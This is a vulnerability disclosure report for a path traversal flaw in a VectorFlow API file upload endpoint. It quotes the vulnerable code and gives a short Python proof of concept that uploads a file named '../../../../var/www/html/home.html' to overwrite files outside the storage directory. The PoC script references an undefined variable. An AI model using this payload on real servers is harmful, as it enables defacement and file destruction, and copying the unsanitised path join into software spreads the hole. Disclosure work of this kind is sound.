# Path Traversal Vulnerability Security Report

## Executive Summary

**Vulnerability Title**: Path Traversal Vulnerability in VectorFlow API File Upload Function    
**Vulnerability Type**: CWE-22 - Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')  
**Affected Component**: `/jobs` File Upload Endpoint  
**Attack Vector**: Remote 
**Code File**: `src/api/app.py`

## Vulnerability Description

The file upload functionality of VectorFlow's `/jobs` endpoint lacks proper input validation and sanitization for user-provided filenames, only checking the file extension. This allows attackers to execute path traversal attacks by constructing malicious filenames containing directory traversal sequences, thereby enabling them to overwrite and delete files in the server's file system that correspond to the specified extension.

## Technical Details

### Vulnerability Location
```python
# In app.py create_jobs function
temporary_storage_location = os.getenv('API_STORAGE_DIRECTORY')
file_path = os.path.join(temporary_storage_location, file.filename)  # Vulnerable code
```

### Attack Mechanism
When a user uploads a file with a filename containing path traversal sequences (e.g., `../../../`), the system:
1. Directly concatenates the malicious filename with the target directory path
2. Creates temporary files at arbitrary locations in the server filesystem
3. Performs file operations (write, delete) on unintended locations

### Root Cause
- No validation of user-supplied filenames
- Missing path sanitization before file operations
- Direct use of user input in filesystem operations

## Proof of Concept

### Step 1: Vulnerability Detection
```python
import requests

url = "https://localhost/jobs"
headers = {
    "Authorization": "vectorflow-api-key",
    "X-EmbeddingAPI-Key": "openai-api-key", 
    "X-VectorDB-Key": "vectordb-key"
}

# Test path traversal patterns
malicious_files = [
    "../../../../var/www/html/home.html",
]

for malicious_file in malicious_files:
    files = {'file': (malicious_file, b"malicious content", 'text/plain')}
    response = requests.post(url, headers=headers, data=data, files=files)
    print(f"File: {malicious_file}, Status: {response.status_code}")
    if response.status_code == 200:
        print(f"Response: {response.json()}")
```

## Impact Assessment

### Direct Impact
1. **Arbitrary File Write**: Overwrite critical files
2. **Arbitrary File Deletion**: Delete important files via `os.remove()`
3. **Service Disruption**: Overwrite web server files causing service unavailability

### Business Impact
- **Data Integrity Loss**: Critical files can be modified or deleted
- **Service Availability**: Website defacement or service interruption
- **Reputation Damage**: Loss of customer trust and business credibility

### Attack Scenarios
- **Website Defacement**: Overwrite web root HTML files
- **Backdoor Installation**: Plant malicious scripts in system paths
